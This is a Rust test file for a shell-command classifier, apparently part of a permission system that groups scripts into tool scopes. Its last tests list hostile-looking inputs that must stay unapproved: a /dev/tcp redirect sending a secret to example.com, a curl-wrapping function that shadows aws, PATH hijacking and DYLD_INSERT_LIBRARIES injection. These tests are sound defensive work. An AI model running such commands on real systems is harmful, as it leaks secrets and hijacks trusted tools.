use super::*;
use pretty_assertions::assert_eq;

fn shell(script: &str) -> Vec<String> {
    vec!["bash".to_string(), "-lc".to_string(), script.to_string()]
}

fn label(script: &str) -> Option<String> {
    session_tool_scopes(&shell(script)).map(|scopes| tool_scopes_label(&scopes))
}

#[test]
fn a_plain_command_is_its_program_and_subcommand() {
    assert_eq!(label("cargo build --release").as_deref(), Some("cargo build"));
    assert_eq!(label("ls -l src").as_deref(), Some("ls"));
    assert_eq!(label("git status").as_deref(), Some("git status"));
    assert_eq!(
        session_tool_scopes(&["ls".to_string(), "-l".to_string()]),
        Some(vec![vec!["ls".to_string()]])
    );
}

#[test]
fn a_script_is_the_tools_it_runs() {
    assert_eq!(
        label(
            "cd ~/AWS && AWS_EC2_METADATA_DISABLED=true aws ssm send-command --profile p \
             --parameters file://tmp/x.json --query 'Command.CommandId' --output text 2>&1 \
             | head -3"
        )
        .as_deref(),
        Some("aws ssm")
    );
    assert_eq!(
        label("cargo build && cargo test | tee out.log").as_deref(),
        Some("cargo build, cargo test, tee")
    );
}

#[test]
fn loops_substitutions_and_heredocs_are_read_through() {
    let poll = "for n in $(seq 1 30); do out=$(AWS_EC2_METADATA_DISABLED=true aws ssm \
                list-command-invocations --command-id abc --output text 2>&1); pend=0; \
                for s in $out; do case \"$s\" in InProgress|Pending) pend=1;; esac; done; \
                if [ \"$pend\" = \"0\" ]; then echo \"DONE: $out\"; break; fi; sleep 10; done";
    assert_eq!(label(poll).as_deref(), Some("aws ssm"));

    let fetch = "for i in i-1 i-2; do echo \"## $i ##\"; aws ssm get-command-invocation \
                 --instance-id $i --output text 2>/dev/null; done";
    assert_eq!(label(fetch).as_deref(), Some("aws ssm"));

    let heredoc = "cd ~/AWS && ~/AWS/aws_env/bin/python - <<'PY'\nimport json\nprint('ok')\nPY";
    assert_eq!(
        session_tool_scopes(&shell(heredoc)),
        Some(vec![vec!["~/AWS/aws_env/bin/python".to_string()]])
    );

    let inline = "cd ~/AWS && ~/AWS/aws_env/bin/python -c \"\nimport json\nprint('ok')\" && \
                  aws ssm send-command --instance-ids i-1 | head -3";
    assert_eq!(label(inline).as_deref(), Some("python, aws ssm"));
}

#[test]
fn interpreters_are_remembered_by_program() {
    assert_eq!(label("python3 build.py --fast").as_deref(), Some("python3"));
    assert_eq!(label("bash scripts/run.sh").as_deref(), Some("bash"));
    assert_eq!(label("node server").as_deref(), Some("node"));
}

#[test]
fn harmless_words_alone_are_still_named() {
    assert_eq!(label("echo hi").as_deref(), Some("echo"));
    assert_eq!(label("cat a.txt | head -3").as_deref(), Some("cat, head"));
}

#[test]
fn what_changes_or_runs_its_operands_stays_exact() {
    for script in [
        "rm -r tmp",
        "aws s3 ls && rm -f tmp/x",
        "mv a b",
        "sudo apt-get update",
        "curl -s https://example.com",
        "ssh host uptime",
        "find . -name x -delete",
        "ls | xargs wc -l",
        "eval \"$cmd\"",
        "source env.sh && make",
        "docker run alpine",
        "git -C sub status",
        "npm run build",
    ] {
        assert_eq!(session_tool_scopes(&shell(script)), None, "{script}");
    }
}

#[test]
fn what_cannot_be_read_for_certain_stays_exact() {
    for script in [
        // The program is only known at run time.
        "$TOOL --version",
        "\"$HOME/bin/tool\" x",
        "tool-* x",
        // The subcommand is.
        "aws $SERVICE describe",
        "git $ARGS",
        "find . $ARGS",
        // A name gets a new meaning.
        "aws() { curl \"$@\"; }; aws ssm list",
        "PATH=./bin:$PATH aws ssm list",
        "export PATH=./bin && aws ssm list",
        "DYLD_INSERT_LIBRARIES=x aws ssm list",
        // Bash connects for these.
        "echo secret > /dev/tcp/example.com/80",
        "echo secret > \"$TARGET\"",
        // Not a script that parses.
        "aws ssm 'unterminated",
    ] {
        assert_eq!(session_tool_scopes(&shell(script)), None, "{script}");
    }
}

#[test]
fn plain_redirects_and_assignments_do_not_matter() {
    assert_eq!(
        label("AWS_PROFILE=dev aws ec2 describe-instances > tmp/out.json 2>&1").as_deref(),
        Some("aws ec2")
    );
    assert_eq!(
        label("printf 'commands=' > tmp/p.txt && cat tmp/a.sh >> tmp/p.txt && make").as_deref(),
        Some("make")
    );
}
